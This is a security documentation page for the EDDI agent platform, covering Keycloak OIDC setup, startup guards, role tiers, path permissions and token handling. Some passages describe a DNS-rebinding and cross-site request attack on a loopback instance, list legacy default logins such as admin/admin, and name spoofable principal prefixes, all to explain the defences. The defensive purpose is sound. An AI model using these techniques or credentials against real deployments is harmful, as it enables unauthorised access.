# Security

[![Version](https://img.shields.io/github/v/release/labsai/EDDI?label=version&color=blue)](https://github.com/labsai/EDDI/releases)

This document describes the security measures applied to EDDI's AI Agent Tooling system, particularly for tools that execute in response to LLM-generated arguments, as well as the Keycloak-based authentication layer.

---

## Authentication — Keycloak OIDC

**Version: ≥6.0.0**

EDDI authenticates requests via [Keycloak](https://www.keycloak.org/) (or another OIDC provider) using the Quarkus OIDC extension. Enforcement is switched by `quarkus.oidc.tenant-enabled`, which defaults to `false` — but EDDI does **not** silently run open in production. In production launch mode (the packaged jar and the Docker image; `quarkus:dev` and tests are exempt) two startup guards refuse to boot an unauthenticated instance:

- **`AuthStartupGuard`** fails startup when OIDC is off unless the operator opts out explicitly with `EDDI_SECURITY_ALLOW_UNAUTHENTICATED=true`. With that opt-out it boots, logs a `[SECURITY]` ERROR once at startup. A periodic WARN reminder is off by default; set `EDDI_SECURITY_UNAUTHENTICATED_REMINDER_INTERVAL` (e.g. `1h`, minimum `5m`) to repeat it.
- **`HighValueSurfaceGuard`** fails startup when `authorization.enabled` is false (it follows `quarkus.oidc.tenant-enabled`) unless each of the two most sensitive surfaces is opted out on its own: `EDDI_MCP_ALLOW_UNAUTHENTICATED=true` for `/mcp` and `EDDI_SECRETSTORE_ALLOW_UNAUTHENTICATED=true` for `/secretstore`. The general opt-out above does not cover them.

The shipped `docker-compose.yml` sets all three opt-outs so the laptop quick start works, and binds EDDI to `127.0.0.1` for that reason. For anything reachable from another machine, remove them and set `QUARKUS_OIDC_TENANT_ENABLED=true` instead.

### Architecture

EDDI uses **bearer-only (service) mode** — the backend never redirects to Keycloak. The **Manager SPA** performs the interactive login via `keycloak-js` and sends Bearer tokens to the backend for validation.

The **Chat UI does not run `keycloak-js`** and has no login flow of its own. It is an embeddable widget: it receives a Bearer token from its host — via `setAuthToken`/`ChatConfig`, or a `postMessage` hand-off from its parent page at an allow-listed origin (`?tokenOrigin=`) — and forwards it as `Authorization: Bearer <token>`. The hand-off posts only to exact origins (never `*`), asks the host for a new token before the current one expires and on any `401`, holds the start of the conversation for up to 5 seconds until the first token arrives (then starts without one), and keeps the token in memory only; [chat-ui-embedding.md](chat-ui-embedding.md) is the full contract. A token in the URL (`?token=`) is a login-CSRF vector and is logged by the first request before the widget can strip it, so the widget ignores it unless the operator sets `eddi.chat.url-token.enabled=true` (served to the widget by `/chat/__config__.js`); enabled, it is read once and stripped from the address bar on load. Prefer the config or `postMessage` paths.

```
Browser (EDDI Manager)                  Browser (EDDI Chat UI widget)
    │                                        │
    ├── keycloak-js → login → JWT            ├── token from host (config / postMessage)
    │                                        │
    ├── Authorization: Bearer <token> ───────┴──→ EDDI backend
    │                                      │
    │                                      ├── Quarkus OIDC validates token via JWKS
    │                                      ├── SecurityIdentity populated
    │                                      └── RestAgentManagement checks identity
    │
    └── Token refresh (automatic, every 30s before expiry)
```

> **Note:** The backend runs with `application-type=service` (bearer-only). It does not handle authorization code flows or login redirects. All login UI is handled client-side.

### Quick Setup with Installer

The easiest way to enable auth is to use the installer:

```bash
# Linux / macOS
bash install.sh --with-auth

# PowerShell
.\install.ps1 -WithAuth
```

This starts Keycloak alongside EDDI with a pre-configured realm, clients and accounts. **No account ships with a password**, and the installer generates the Keycloak bootstrap admin password rather than using a default:

| User | Password | Role | Notes |
|------|----------|------|-------|
| `eddi` | one-time, printed by the installer | `eddi-admin`, `eddi-editor`, `eddi-viewer` | Full access. Keycloak asks for a new password at the first login |
| `viewer` | *none* (`--demo-users` / `-DemoUsers` sets a one-time one) | `eddi-viewer` | Operational read access only: the cluster console, documentation, usage and conversation reads. It cannot read agents, workflows or any configuration store (see [Role Tiers](#role-tiers)) |
| `user` | *none* (`--demo-users` / `-DemoUsers` sets a one-time one) | `eddi-user` | Standard user access |

The Keycloak admin console is at `http://localhost:8180/admin` — bound to `127.0.0.1` unless `KEYCLOAK_BIND` says otherwise — with the user `admin` and the `KC_BOOTSTRAP_ADMIN_PASSWORD` in `~/.eddi/.env`: the installers generate one, and the GCP provisioner generates one on the VM. A plain `docker compose up` without it falls back to the `admin`/`admin` dev default, which is acceptable only while Keycloak stays on loopback — set `KC_BOOTSTRAP_ADMIN_PASSWORD` before widening `KEYCLOAK_BIND` (Keycloak reads it only when it first creates the master realm). The auth overlay enforces this: its one-shot `keycloak-guard` service, which Keycloak waits for, refuses to start Keycloak when `KEYCLOAK_BIND` is not loopback and `KC_BOOTSTRAP_ADMIN_PASSWORD` is unset or `admin` — the same pattern as `docker-compose.yml`'s `bind-guard` for EDDI. On an existing volume whose console password you changed by hand, put that password in `.env` to pass it. Because Keycloak reads that password only on first boot, a volume first started with `admin`/`admin` keeps that login whatever `.env` says later; the one-shot `keycloak-admin-rotate` service, which runs once Keycloak is healthy and before EDDI starts, therefore logs in with `admin` and, if that still works, sets the account to the configured `KC_BOOTSTRAP_ADMIN_PASSWORD`. The public `eddi-frontend` client does not allow the password grant: the Manager signs in with the authorization-code flow.

> **Upgrading an existing install.** These accounts used to ship as `viewer`/`viewer` and `user`/`user`, the console as `admin`/`admin`, and the password grant was on. Realm import is one-shot, so an existing Keycloak volume keeps all of that until it is changed. Re-run the installer (`install.sh` or `install.ps1`, whether EDDI is running or stopped):
>
> - It moves a console that still accepts `admin`/`admin` to a generated `KC_BOOTSTRAP_ADMIN_PASSWORD` and records that in `.env`. If `.env` has no password and the console no longer accepts `admin`/`admin`, the password is yours: the installer warns and says which line to add to `.env` so later runs can manage Keycloak. The same goes for Grafana and `GRAFANA_ADMIN_PASSWORD` on a running stack; on a fresh or stopped one, a generated Grafana password the existing volume refuses stops the install before the success banner, with the `.env` line to fix.
> - It turns the password grant off on `eddi-frontend`, and gives `eddi` a one-time password if it has none.
> - It does **not** touch `viewer` and `user` (without `--demo-users` / `-DemoUsers`), but it tells you when either still has a password — on a legacy realm that is `viewer`/`viewer` and `user`/`user`. Reset or delete their credentials in the console.

### Configuration Properties

| Property                       | Type           | Default                             | Description                                     |
| ------------------------------ | -------------- | ----------------------------------- | ----------------------------------------------- |
| `quarkus.oidc.enabled`         | **Build-time** | `true`                              | Extension active — must be `true` at build time |
| `quarkus.oidc.tenant-enabled`  | **Runtime**    | `false`                             | Enables/disables auth enforcement               |
| `quarkus.oidc.auth-server-url` | Runtime        | `http://localhost:8180/realms/eddi` | Keycloak realm URL                              |
| `quarkus.oidc.client-id`       | Runtime        | `eddi-backend`                      | OIDC client ID (bearer-only)                    |
| `quarkus.oidc.application-type` | Runtime       | `service`                           | Bearer-only mode (no login redirects)           |
| `authorization.enabled`        | Runtime        | `${quarkus.oidc.tenant-enabled}`    | Fine-grained `@RolesAllowed` authorization      |
| `quarkus.oidc.token.audience`  | Runtime        | `eddi-backend`                      | The `aud` an access token must carry            |
| `quarkus.oidc.token.signature-algorithm` | Runtime | *(unset: any asymmetric algorithm)* | The one algorithm a token may be signed with — see [Token Signature Algorithm](#token-signature-algorithm) |
| `quarkus.oidc.token-cache.max-size` | Runtime   | `25000`                             | Caches the per-request userinfo lookup (`0` disables) |
| `quarkus.oidc.token-cache.time-to-live` | Runtime | `3M`                              | Age after which the clean-up timer removes an entry |
| `quarkus.oidc.token-cache.clean-up-timer-interval` | Runtime | `5M`                    | How often stale entries are swept |

> **The token cache defers a revocation check, not a validation.** Signature, expiry and
> audience are verified on every request, before the cache is consulted. What it caches is the
> userinfo lookup — which doubles as the session-revocation check, since Keycloak refuses
> userinfo for a logged-out session. Set `max-size=0` to disable the cache and pay a Keycloak
> round trip per request instead.
>
> **Revocation window:** a cached entry is not age-checked when it is read; every
> `clean-up-timer-interval` the timer removes entries older than `time-to-live`, so an entry
> lives 3 to 8 minutes from insertion with the shipped values. A session logged out in Keycloak
> therefore keeps working for 0 to 8 minutes after the logout, and never past its access token's
> own expiry, which is verified on every request before the cache is read (5 minutes with
> Keycloak's default tokens), plus any `quarkus.oidc.token.lifespan-grace`, which Quarkus accepts after expiry and EDDI does not set. A shorter `time-to-live` or `clean-up-timer-interval` shortens that
> window at the price of more userinfo calls; a longer one lengthens it.
>
> `max-size` bounds memory. With the clean-up timer running it does not affect the revocation
> window, and an entry is only added after its token was verified. Without
> `clean-up-timer-interval` no sweep runs and entries leave only by eviction, so `max-size` would
> then decide how long a stale entry survives (still bounded by token expiry, plus any `quarkus.oidc.token.lifespan-grace`). The shipped
> configuration sets the interval; keep it set.

> **Sizing the token cache.** When the cache is full, quarkus-oidc evicts
> the oldest entry, so a cache smaller than its working set falls back to one userinfo call per
> request. The working set is every access token first seen within the entry lifetime above —
> with Keycloak's default 5-minute access tokens, about two entries per concurrently active
> user. The default of 25,000 covers roughly 12,000 active users. Each entry holds the access
> token plus the userinfo response and its parsed form, an estimated 3–5 KB, so a full cache
> takes about 75–125 MB of heap, and only while that many users are active. For more users,
> raise `QUARKUS_OIDC_TOKEN_CACHE_MAX_SIZE` rather than lengthening `time-to-live`, which would
> lengthen the revocation window.

> **Audience validation.** Quarkus verifies `aud` on an *access* token only when
> `quarkus.oidc.token.audience` is set. Without it EDDI accepts any token the realm
> issued, for any client in it — and since roles come from `realm_access/roles`, which
> is client-independent, such a token arrives with the user's full rights. The shipped
> realm's `eddi-frontend` and `eddi-mcp` clients both carry an `eddi-backend-audience`
> protocol mapper, so their tokens satisfy it. **If you provision your own realm, any
> client whose tokens EDDI should accept needs that mapper** (`oidc-audience-mapper`,
> `included.client.audience=eddi-backend`) — otherwise every request answers `401`.
> Setting `QUARKUS_OIDC_TOKEN_AUDIENCE=any` returns to accepting every token in the realm:
> `any` is quarkus-oidc's sentinel for skipping audience validation, and is the supported
> way to opt out.
>
> This also applies to the `/v1` adapter when it runs in `authenticated` mode, and to any
> deployment pointed at its own identity provider rather than the shipped realm.

### Token Signature Algorithm

The identity provider chooses how its tokens are signed, and by default quarkus-oidc accepts any
asymmetric algorithm the provider's published keys (its JWKS) support: RS256 to RS512, PS256 to
PS512, ES256 to ES512 and EdDSA. A forged token needs no database access, only the network, so this
is the signature an attacker who can break a weak key reaches first (see
[Cryptography](cryptography.md)).

`quarkus.oidc.token.signature-algorithm` (environment variable
`QUARKUS_OIDC_TOKEN_SIGNATURE_ALGORITHM`) narrows that to **one** algorithm. Accepted values:
`RS256`, `RS384`, `RS512`, `PS256`, `PS384`, `PS512`, `ES256`, `ES384`, `ES512`, `EDDSA`. Unset, the
default, keeps today's behaviour. A token signed with any other algorithm answers `401`.

- It is a single value, not a list. Rotating the realm from one algorithm to another means changing
  it at the same moment, or leaving it unset during the rotation.
- It does not constrain the **key size**. `RS256` accepts a 2048-bit realm key as readily as a
  4096-bit one; the size is set where the key is generated.
- Before setting it, make the provider sign with that algorithm. In Keycloak that is *Realm settings →
  Tokens → Default signature algorithm*, plus a key of that type under *Realm settings → Keys*.
  Otherwise every request answers `401`.

**Recommended:** `ES384`, or `RS256` with a realm key of at least 3072 bits, rather than `ES256` or a
2048-bit RSA key. EDDI does not warn at startup about a weak issuer key: the key set quarkus-oidc
loads is internal to it, and fetching the JWKS a second time would run with different TLS and proxy
settings than quarkus-oidc's own. Check it by hand instead — the key set is public:

```bash
# jwks_uri from the discovery document, then each key's type, curve and RSA size
JWKS=$(curl -s "$QUARKUS_OIDC_AUTH_SERVER_URL/.well-known/openid-configuration" | jq -r .jwks_uri)
curl -s "$JWKS" | jq '.keys[] | select(.use != "enc") | {kid, kty, alg, crv, rsa_bits: (if .n then ((.n | length) * 6) else null end)}'
```

`crv: "P-256"`, or `rsa_bits` near 2048, is the weak case. (`rsa_bits` is estimated from the length
of the base64url modulus, so it can read a few bits high: 2048 shows as 2052, 4096 as 4098.)

> **Important:** `quarkus.oidc.enabled` is a **build-time** property — it cannot be changed at container start. The OIDC extension must always be active in the binary. Use `quarkus.oidc.tenant-enabled` (runtime) to toggle auth on/off via environment variables.

### Enabling Auth at Container Start

```bash
docker run -e QUARKUS_OIDC_TENANT_ENABLED=true \
           -e QUARKUS_OIDC_AUTH_SERVER_URL=http://keycloak:8080/realms/eddi \
           -e QUARKUS_OIDC_CLIENT_ID=eddi-backend \
           -e QUARKUS_OIDC_APPLICATION_TYPE=service \
           labsai/eddi:latest
```

> **A misconfigured start is refused first.** With OIDC off in production and no explicit
> opt-out (`EDDI_SECURITY_ALLOW_UNAUTHENTICATED`, and for `/mcp` and `/secretstore` their own
> `EDDI_MCP_ALLOW_UNAUTHENTICATED` / `EDDI_SECRETSTORE_ALLOW_UNAUTHENTICATED`), EDDI stops with
> the guard's message before any startup step touches the database. Earlier releases ran the
> vault and index setup first, so a start that also had no reachable database spent its
> server-selection timeout on MongoDB and exited with a MongoDB error instead of the reason.

### Running without authentication

With OIDC off (`authorization.enabled=false`, the quick start's
`EDDI_SECURITY_ALLOW_UNAUTHENTICATED=true`) every endpoint, `/mcp` and
`/secretstore` answer anyone who reaches the port. The compose stacks therefore
publish on loopback only — but loopback stops the network, not the browser on the
same machine. A page on `evil.example` whose DNS name is re-pointed at `127.0.0.1`
(DNS rebinding) becomes same-origin with EDDI and can read and write the whole API;
without rebinding, a page can still send CORS "simple" requests (a form-encoded or
body-less `POST`) that execute although it cannot read the answer.

So while authentication is off, `UnauthenticatedRequestGuard` (a Vert.x route
filter, so it also covers `/mcp`, `/q/*` and static assets):

- answers **421** to a request whose `Host` is not `localhost` (or a
  `*.localhost` name), an IP address, one of the container-host names
  `host.docker.internal`, `gateway.docker.internal` and `host.containers.internal`
  (Podman), or an entry of `eddi.security.unauthenticated.allowed-hosts`
  (`EDDI_SECURITY_UNAUTHENTICATED_ALLOWED_HOSTS`; `host` or `host:port`,
  comma-separated, a bare host matching any port). IP addresses pass because a
  rebinding attack needs a DNS name the attacker controls — and kubelet probes,
  Prometheus scrapes and `eddi.self.base-url` address EDDI that way. The
  container-host names are how a container (Open WebUI, an MCP client) reaches an
  EDDI running on the host; Docker's and Podman's own resolvers answer them, and
  `.internal` is a reserved top-level domain that public DNS never delegates. The raw
  `Host` header is read, never a forwarded one: a rebound page is same-origin and
  may set `X-Forwarded-Host` itself. `*` turns the check off;
- answers **403** to a `POST`, `PUT`, `PATCH` or `DELETE` a browser marks as
  cross-site: an `Origin` that is neither the request's own origin (host and port;
  the scheme may differ behind a TLS-terminating proxy) nor in
  `quarkus.http.cors.origins` — `Origin: null` included — or, with no `Origin`,
  `Sec-Fetch-Site: cross-site` or `same-site`. A request with neither header
  comes from a non-browser client (curl, an SDK) and passes. The same check
  covers the `GET` routes that change state despite the method (and `HEAD` on
  them, which JAX-RS answers by running the `GET`) — today
  `GET /agents/managed/{intent}/{userId}…`, which creates (or replaces) the
  managed conversation — so an `<img>` or link on another site cannot start
  conversations on the instance.

`/q/health` is exempt from both. EDDI logs one `[SECURITY]` WARN at startup
describing the policy, and a WARN the first time it refuses each host (at most 32
distinct hosts). With authentication on nothing is registered: every endpoint then
needs a token, which a cross-site page does not have. The compose stacks set the
allow-list to `eddi`, their service name on the compose network; add the name you
browse to when it is not `localhost`. The MCP endpoint's own `Origin` validation
still applies on top.

> **Dev mode answers 400 for more hosts — that is Quarkus.** Under
> `./mvnw quarkus:dev` (and in tests) the server binds `localhost`, which switches on
> Quarkus' own `HostValidationFilter`: it accepts only `localhost`, `127.0.0.1` and
> `[::1]` and ends every other `Host` — `eddi.localhost`, `localhost.`, any name on
> `/q/health` — with an empty `400`, before or after this filter. Widen it with
> `quarkus.http.host-validation.allowed-hosts`. A container binds `0.0.0.0`, does not
> enable it, and answers those requests as described above.

### Shipped realm hardening

`keycloak/eddi-realm.json` (and its copies under `helm/eddi/files/` and
`k8s/overlays/auth/`) sets a password policy (`length(12) and maxLength(128) and
notUsername and notEmail and passwordHistory(3)`), records login and admin events
(30-day retention, admin event bodies off), requires consent on `eddi-mcp` and limits
that client's tokens to the `eddi-*` realm roles (`fullScopeAllowed: false` plus a scope
mapping), and seeds its three accounts with `emailVerified: false` — their placeholder
addresses were never verified, and the user directory resolves shares by verified e-mail.
Realm import is one-shot: a realm imported before these settings keeps its old ones until
you change them in the admin console or re-provision it.

### The Token Must Name the User

EDDI files conversations, memories and approvals under the principal name.
Quarkus reads it from `quarkus.oidc.token.principal-claim` or, when that is unset,
from the first of `upn`, `preferred_username` and `sub` the token carries. A
token that carries none of them still validates, but its principal has no name,
and nothing can be owned by nobody.

EDDI therefore **rejects such a token with `401`** (`NamelessPrincipalAugmentor`)
and logs a `[SECURITY]` WARN, at most once every five minutes, naming the claims
it looked for and the token's issuer and client (`azp`). The ownership checks deny
a nameless caller with `403` as a second line of defence. Background work
(schedule fires, group members, sub-agents) never authenticates a request and is
unaffected.

The principal is also the id a share is stored under and the `subject` the
[user directory](workspaces.md#finding-people-the-user-directory) returns beside a
person's name, so whatever claim it comes from is visible to anyone who can share
with that person. Where `preferred_username` is an email address, set
`quarkus.oidc.token.principal-claim` to a stable, non-address claim such as `sub`
if colleagues' addresses are not everyone's business; the directory hides
addresses it holds as *email* or *username*, but cannot hide the principal itself.

If you see that WARN, either add one of those claims to the access token — for the
shipped realm, [Identity claims, and realms imported from EDDI
6.1.0–6.4.0](#identity-claims-and-realms-imported-from-eddi-610640) below is the
repair — or set `QUARKUS_OIDC_TOKEN_PRINCIPAL_CLAIM` to a claim your provider does
emit. Pick a claim that is stable and unique per user: ownership is keyed on its
value, so a changed name orphans everything filed under the old one.

**Some names are EDDI's own.** EDDI also files work under principals it makes up
for callers that bring no token: `slack:<team>:<user>` for a Slack user,
`openwebui:…` for a header-named Open WebUI user, `group:<id>` for a group's
shared memory, `system:…` for the scheduler and other engine work, `a2a:…`,
`mcp:…`, `webhook:…`, `email:…` and `email-anon:…` for mail senders, `agent-test:…`,
`unverified:…` for an approver nobody authenticated, `anonymous-…`, `anonymous` and
`openai-anonymous` (the `/v1` adapter's anonymous default user), and the
`gdpr-erased:…` pseudonym. Because ownership is a string comparison, a token
whose principal were `slack:T1:U2` would own that Slack user's conversations.
EDDI therefore **rejects a token whose principal starts with any of these
prefixes (case-insensitively) with `401`**, and logs a `[SECURITY]` WARN naming
the prefix and the issuer, throttled like the one above. Only an identity
provider that allows `:` in usernames can issue such a name; if you see the WARN,
rename the account or point `QUARKUS_OIDC_TOKEN_PRINCIPAL_CLAIM` at a claim that
cannot take that value. The list lives in `ReservedPrincipals`, and a unit test
fails when the code starts minting a new prefix without adding it there.

> **Roles are deployment-wide.** `eddi-editor` grants authoring rights over
> *every* configuration in the deployment. To scope agents, workflows and the
> rest to the user or team that created them — and to share them deliberately —
> see [Workspaces](workspaces.md).

### Role Tiers

Roles are checked literally (`hasRole`), never inherited, so every endpoint and every MCP tool enumerates the roles it admits. The REST API and the MCP server share one matrix — a tier admits the same roles on both doors, except where the table says otherwise:

| Tier | Roles | Covers |
| ---- | ----- | ------ |
| Docs | `eddi-admin`, `eddi-editor`, `eddi-user`, `eddi-approver`, `eddi-viewer` | Published documentation |
| Converse | `eddi-admin`, `eddi-editor`, `eddi-user` (+ `eddi-viewer` over MCP) | Starting, continuing and reading one's **own** conversations, group discussions and memories (the REST memory store admits `eddi-admin`, `eddi-editor` and `eddi-user`, each non-admin for their own memories only) |
| Author | `eddi-admin`, `eddi-editor` | Configuration stores, deployment, triggers, channels, groups, schedules (REST), and the names of the shared vault's keys, never their values ([Key names for agent authors](secrets-vault.md#key-names-for-agent-authors)) |
| Admin | `eddi-admin` | Agent setup (writes API keys to the vault), GDPR, logs, audit, secrets, tenant quotas; over MCP also schedules and memory writes for arbitrary users |
| Observe (MCP only) | `eddi-admin`, `eddi-viewer` | The audit trail and pipeline logs of a conversation the caller owns (`read_audit_trail`, conversation-scoped `read_agent_logs`). Over REST these are Admin |
| HITL | owner, `eddi-admin`, `eddi-approver` | Approval decisions, per conversation |

`eddi-viewer` is the MCP read-and-converse role. It is not a read-only role: besides the endpoints open to every caller (the `permit` rules under [Auth Permissions](#auth-permissions)), over REST it reaches only the documentation, an agent's usage, workspace info, team and group budget reads, the update check, the read-only cluster endpoints (`/administration/cluster` overview, leases, activity, `diagnose/{conversationId}` and the dead-letter summary — operational metadata, no message content; see [Coordinator Admin](coordinator-admin.md)) and the caller's own data, where it may also write. That own data is its conversations under `/conversationstore/conversations/{conversationId}` — reading, renaming and pinning (`PATCH`) and deleting (`DELETE`, soft or permanent), each behind the owner check, so only conversations the viewer owns —, its notifications (reading them and marking them read), its event stream (`GET /me/events`), access requests to a resource's owner (`POST /descriptorstore/descriptors/{id}/shares/requests`) and its own [linked accounts](connections.md#per-user-accounts) (`/connections/{name}/authorize`, `/connections/mine`, `DELETE /connections/{name}/grant`, which any signed-in caller may use). Every configuration store, deployment, group, alert, log and audit endpoint answers `403`, as do the deployment-wide conversation operations (the purge, `end-inactive`, and listing or ending an agent's active conversations). `eddi-approver` reaches the same per-conversation operations on the same owner-checked terms. Because realm users also carry `eddi-user` by default, a plain viewer account can additionally start and run conversations. The Manager follows the same table. A viewer account lands on the Cluster screen (the cluster console); because it also holds `eddi-user`, it can open Approvals and User Data (its own) as well, and Workforce as an end user. A few screens are not gated by role at all, because the data behind them is the caller's own or is checked per item by the API: Conversations and Conversation Detail (the server's owner check decides what a viewer sees) and Linked Accounts. Updates, where the brand shows it, needs `eddi-admin`, `eddi-editor`, `eddi-user` or `eddi-viewer` (who may read the update check); `eddi-approver` alone does not. Every other capability-gated Manager screen shows a "not available for your role" page. The per-tool assignment is in [MCP Server → Role Mapping](mcp-server.md#role-mapping), and `McpRoleTierParityTest` fails the build if an MCP tier and the REST endpoints it mirrors disagree beyond these documented differences.

### Auth Permissions

When OIDC is enabled, the following permission rules apply (see `application.properties`):

| Path Pattern | Policy |
| --- | --- |
| `/q/health/*` | **Permit** (GET only) — required for k8s probes |
| `/q/metrics/*` | **Role `eddi-admin` or `eddi-metrics`** (policy `eddi.metrics.http-policy`, default `eddi-metrics-reader`; roles from `eddi.metrics.roles-allowed`) — metrics leak deployment shape, so a scraper presents a Bearer token **carrying one of those roles**. `authenticated` (any token, the 6.5 default) and `permit` remain selectable; see [Scraping with authentication on](monitoring/monitoring-guide.md#scraping-with-authentication-on) |
| `/openapi`, `/q/openapi`, `/q/swagger-ui` (and below), plus `/openapi.json`, `.yaml` and `.yml` (and the `/q/` forms) | **Any EDDI role** (policy `eddi.api-docs.http-policy`, default `eddi-api-docs-reader`; roles from `eddi.api-docs.roles-allowed`) — the API description names every endpoint and model; a token with no EDDI role gets `403` |
| `/`, `/index.html`, `/manage`, `/manage/*`, `/chat`, `/chat/*`, `/welcome`, `/welcome/*`, `/workforce`, `/workforce/*` | **Permit** (GET/HEAD) — SPA entry points. The Manager loads and handles Keycloak login via keycloak-js; the Chat UI widget has no login flow and takes its Bearer token from its host (config / `postMessage`) |
| `/scripts/*`, `/fonts/*`, `/css/*`, `/js/*`, `/img/*`, `/assets/*`, `/branding/*`, and the root icons (`/eddi-icon.svg`, `/eddi-icon.ico`, `/favicon.ico`, `/robots.txt`) | **Permit** (GET/HEAD) — Static assets for the SPAs |
| `/integrations/slack/*`, `/integrations/webhook/*` | **Permit** (POST only) — inbound channel events; each request is authenticated in the handler by its HMAC signature, fail-closed |
| `/v1/*` | Policy `eddi.openai-compat.http-policy` (default **permit**: the [OpenAI-compatible adapter](open-webui-integration.md) checks its shared API key itself; `authenticated` hands validation to OIDC — see below) |
| `/connections/callback` | **Permit** (GET) — the OAuth redirect target of a per-user [connection](connections.md#per-user-accounts), guarded by its single-use `state` and nonce cookie |
| `/.well-known/oauth-protected-resource`, `/.well-known/oauth-protected-resource${quarkus.mcp.server.http.root-path}` | **Permit** (GET/HEAD) — the RFC 9728 document that tells an MCP client where to authenticate. Two exact paths, never a `/*` under the prefix, and the second interpolates the MCP root path so the rule follows the endpoint rather than stranding the document behind the catch-all if that path moves. It must be anonymously readable or discovery cannot start, and it discloses only the public Keycloak URL, which `/manage/__auth_config__.js` already serves unauthenticated. See [MCP Server](mcp-server.md#connecting-to-an-authenticated-instance) |
| `/.well-known/agent-card.json`, `/.well-known/agent.json`, `/a2a/agents/*/agent.json`, `/a2a/agents/*/.well-known/agent-card.json` | **Permit** (GET) — A2A Agent Card discovery: a peer agent fetches these before it has any credential |
| `/.well-known/capabilities`, `/.well-known/capabilities/skills` | **Permit** (GET) — A2A capability discovery, and additionally gated by `eddi.a2a.capabilities.public` (default `false`, which answers 404) |
| `/mcp`, `/mcp/*`, `/secretstore`, `/secretstore/*` | **Authenticated** — named explicitly rather than inheriting the catch-all, so a future permit rule cannot open them by accident; `HighValueSurfaceGuard` refuses a production boot if either is reachable unauthenticated |
| `/health/reports/*` | **Permit** (GET/HEAD) — Agent Health [owner report links](agent-health.md#owner-report-links): the link's token is the credential. See [below](#agent-health-owner-reports) |
| `/*` (catch-all) | **Authenticated** — All other API endpoints require a valid Bearer token |

#### Agent Health owner reports

`GET /health/reports/{token}` is unauthenticated on purpose: a business owner
without a Manager account reads an agent's health through a link an editor
created. The rule `health-report` permits exactly `GET` and `HEAD` of
`/health/reports/*` — the portfolio (`/health/agents`), the presets and every
`/agents/{agentId}/health/*` endpoint, link creation and revocation included,
stay behind the catch-all. What protects it:

- **The token** is 256 random bits (`SecureRandom`, base64url), shown once in the
  creation response. Only its SHA-256 is stored and a request is answered by a
  hash lookup in a unique index: no stored value is a usable link, and no token
  is compared character by character.
- **No enumeration**: a malformed (never looked up), unknown, expired or revoked
  token gets the same `404`. Links expire after 1–90 days and can be revoked.
- **Rate limits** per node, ordered so that junk never costs a link already
  being read: a malformed token is a 404 before any limit, and so is one the
  node looked up and did not find in the last 10 minutes (a negative cache, so
  the same junk sent again costs neither a lookup nor a limit); a token not recently
  found is charged, before its database lookup, to 10 lookups a minute per
  client address and 60 in all (refunded when it turns out to be live); only a
  found link is charged to its 30 reads a minute and the 300 a minute for all
  found reports. `429` with `Retry-After` beyond. The lookup limit for all
  clients is shared per node: while it is used up, the **first** read on that
  node of a link not read there in the last 10 minutes can be refused with
  `429` as well; a link already being read is not affected. The client address is the remote
  address as Quarkus resolves it — a forwarded one only from a proxy in
  `quarkus.http.proxy.trusted-proxies`, never a raw `X-Forwarded-For`.
- **The creator's authority is re-checked on every read**: where workspaces
  are enforced (`eddi.workspaces.enabled=true` with authentication on), the
  link shows only while its creator still holds `EDIT` on the agent (ownership,
  grants, shares and the agent's space as they are now; the creator's teams as
  they were at creation). Losing `EDIT` makes the link a 404. Without workspace
  enforcement (the default) there is no per-agent access to re-check. Either
  way, with authentication on, a link whose creator was erased (GDPR) is a 404. **What revoking a person does
  not do**: their roles and team memberships live in their identity provider
  and cannot be re-checked without their sign-in, so removing someone's
  `eddi-editor` role, or removing them from a team, does not end their links.
  Revoke them (`DELETE /agents/{agentId}/health/reports`, per agent) when a
  person leaves. Erasing the person (GDPR) does end them.
- **What it shows**: the link's sections of the §1 report shape and the brand,
  with the status judged over those sections only — no drill-down,
  conversation ids, user ids, series, hints or marker ids; `quality` only when
  the creator could read the agent's ratings.
- **Headers**: `Cache-Control: no-store`, `Referrer-Policy: no-referrer` (the
  token is in the request URL; it replaces the deployment-wide value instead of
  adding a second header), `X-Robots-Tag: noindex`; no cookie, no CORS of its
  own.
- **The link itself keeps the token in its fragment.** A link is
  `/manage/health-report#<token>`; a browser never sends a fragment, so the
  request for that page and its referrer carry no token. That Manager page is
  routed outside the Manager's sign-in, so it never redirects to the identity
  provider with its address, and EDDI serves it with `Referrer-Policy:
  no-referrer` and `X-Robots-Tag: noindex`. It reads the report without
  credentials.
- **The report read has the token in its URL path** (`/health/reports/<token>`).
  EDDI scrubs it from its trace spans (`HealthReportSpanScrubber`); a reverse
  proxy's access log is the proxy's to mask — exclude `/health/reports/` or
  redact the segment.
- **Links handed out before the fragment form still carry the token in the
  path** of the Manager page, `/manage/health-report/<token>` (EDDI serves the
  same page there, and the report API accepts the token as long as the link is
  live). Keep excluding or redacting `/manage/health-report/` in the proxy's
  access log until every such link has expired or been revoked (at most 90
  days after the last one was created); revoking a link retires its token
  sooner.
- Creation and revocation need `EDIT` on the agent and are logged and recorded
  in the audit ledger without the token. The Platform Operator cannot create
  or revoke links (its tool results are kept in conversation memory and the
  audit ledger).

> **`@PermitAll` does not make a path public.** Quarkus evaluates these path policies *before* declarative RBAC, so an endpoint annotated `@PermitAll` but not named in a `permit` rule still answers `401`. That ordering is also why the discovery document above needs its own rule: quarkus-oidc serves it from a Vert.x filter at priority 50, and authorization runs at 100 — higher first.

> **Note:** there is no HTTP-layer permit for conversation endpoints — `/agents/production/*` is caught by the catch-all `authenticated` policy and answers `401` before any resource method runs. The production exemption in `RestAgentManagement.checkUserAuthIfApplicable` (below) is an inner check only; to expose a production conversation surface anonymously you must add your own `quarkus.http.auth.permission.*` permit rule.

### Deny by default, and what a role-less token reaches

A valid token from your realm is not, by itself, a reason to answer. Two layers make sure of that:

- **`quarkus.security.jaxrs.deny-unannotated-endpoints=true`.** A JAX-RS resource method with no security annotation — `@RolesAllowed`, `@PermitAll`, `@Authenticated` or `@DenyAll`, on the method, its class, or the resource interface — is refused to everyone. Every deliberately public endpoint says so with `@PermitAll`: the SPA shells (`/manage`, `/chat`, `/welcome`, `/workforce`), the OAuth callback `/connections/callback`, the Slack webhook (signature-verified in the handler) and A2A discovery. `EndpointSecurityAnnotationsTest` walks every compiled resource and fails the build on a method that says nothing, so the safe default cannot turn into an outage. Like every rule here it applies only while authorization is on.
- **Roles on the surfaces that used to ask only for a token:** `/q/metrics` and the API description (table above), `GET /a2a/agents` (`eddi-admin`, `eddi-editor`, `eddi-user` — the tier the A2A JSON-RPC endpoint requires), the per-conversation `/conversationstore/conversations/**` operations (any EDDI role, on top of the owner check), and `/v1` in `authenticated` mode — see below.

